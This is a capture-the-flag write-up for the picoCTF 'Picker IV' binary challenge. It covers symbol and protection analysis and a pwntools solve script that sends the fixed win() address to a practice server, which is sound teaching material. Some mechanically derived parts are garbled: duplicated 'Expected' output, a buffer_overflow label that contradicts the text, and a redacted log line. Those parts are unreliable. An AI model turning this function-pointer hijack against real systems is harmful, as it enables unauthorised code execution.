# Picker IV

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6AFF61531450313C`
> Repository: RazEini/ctf-writeups
> Original path: picoCTF/Binary_Exploitation/Picker_IV/README.md
> Source: https://github.com/RazEini/ctf-writeups/blob/3e5ab2932b4f6d8cd37897816fa662f4bfaa7b40/picoCTF/Binary_Exploitation/Picker_IV/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** picoCTF informational
**Difficulty:** medium

## Description

The binary prompts the user for a memory address in hexadecimal, converts it into a function pointer, and jumps to it, executing whatever code resides at that location.

## Concept

File type The binary is not stripped, so its symbol table is intact:

## Objective

Reproduce the documented solution for Picker IV and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Analysis
- Analysis (command 2)
- Mitigations & Binary Protections
- Exploit Script (`solve.py`)

## Tools

netcat, python, pwntools, gdb, checksec, file

## Phases

### analysis: Analysis

File type The binary is not stripped, so its symbol table is intact:

```bash
file picker-IV
```

**Expected:** picker-IV: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, not stripped
...
000000000040129e T win

### analysis: Analysis (command 2)

File type The binary is not stripped, so its symbol table is intact:

```bash
nm picker-IV | grep win
```

**Expected:** picker-IV: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, not stripped
...
000000000040129e T win

### analysis: Mitigations & Binary Protections

Note on PIE: The absence of PIE (Position Independent Executable) is the key protection that allows the address of win() to remain fixed in memory (0x40129e) across every run, making a direct, static jump possible.

```bash
gdb ./picker-IV
gef> checksec
[+] checksec for './picker-IV'
Canary        : ✔  # Enabled (but irrelevant, no buffer overflow needed)
NX            : ✔  # Non-Executable stack
PIE           : ✘  # Position Independent Executable disabled -> Static win() address (0x40129e)
```

### exploitation: Exploit Script (`solve.py`)

Perform the documented Exploit Script (`solve.py`) step.

```python
from pwn import *

# Load ELF binary
elf = ELF('./picker-IV')
win_addr = hex(elf.symbols['win'])[2:]  # Strip '0x' prefix

log.info(f"Target 'win' address: <REDACTED_FLAG>")

# Allows running locally ($ python3 solve.py LOCAL) or remotely ($ python3 solve.py)
if args.LOCAL:
    r = process('./picker-IV')
else:
    r = remote('saturn.picoctf.net', 50939)

r.recvuntil(b"excluding '0x': ")
r.sendline(win_addr.encode())

print(r.recvall().decode())
```

### exploitation: Exploit Script (`solve.py`) (command 2)

Perform the documented Exploit Script (`solve.py`) step.

```bash
# Run against remote server
python3 solve.py

# Run locally
python3 solve.py LOCAL
```

## Lessons Learned

- Unstripped binaries expose their symbol table, making sensitive functions such as win() easy to locate with nm or pwntools.ELF.
- Automating exploitation with pwntools produces reliable, repeatable results compared to manually extracting and pasting addresses via netcat.
- Allowing user-controlled input to become a jump target is arbitrary code execution by design, requiring no memory corruption.
- Function Pointer Hijacking: Arbitrary control over a function pointer (void (*func)() in C) completely bypasses traditional stack protections (like Canaries or NX) since control flow is handed directly to user-supplied memory addresses.
- PIE Impact on Symbol Resolution: If PIE were enabled, static symbol extraction via elf.symbols['win'] would only give an offset rather than an absolute address, requiring a memory leak (like a format string vulnerability) to calculate the runtime base address.

## Source

- Repository: `RazEini/ctf-writeups`
- Path: `picoCTF/Binary_Exploitation/Picker_IV/README.md`
- Commit: `3e5ab2932b4f6d8cd37897816fa662f4bfaa7b40`
- URL: https://github.com/RazEini/ctf-writeups/blob/3e5ab2932b4f6d8cd37897816fa662f4bfaa7b40/picoCTF/Binary_Exploitation/Picker_IV/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
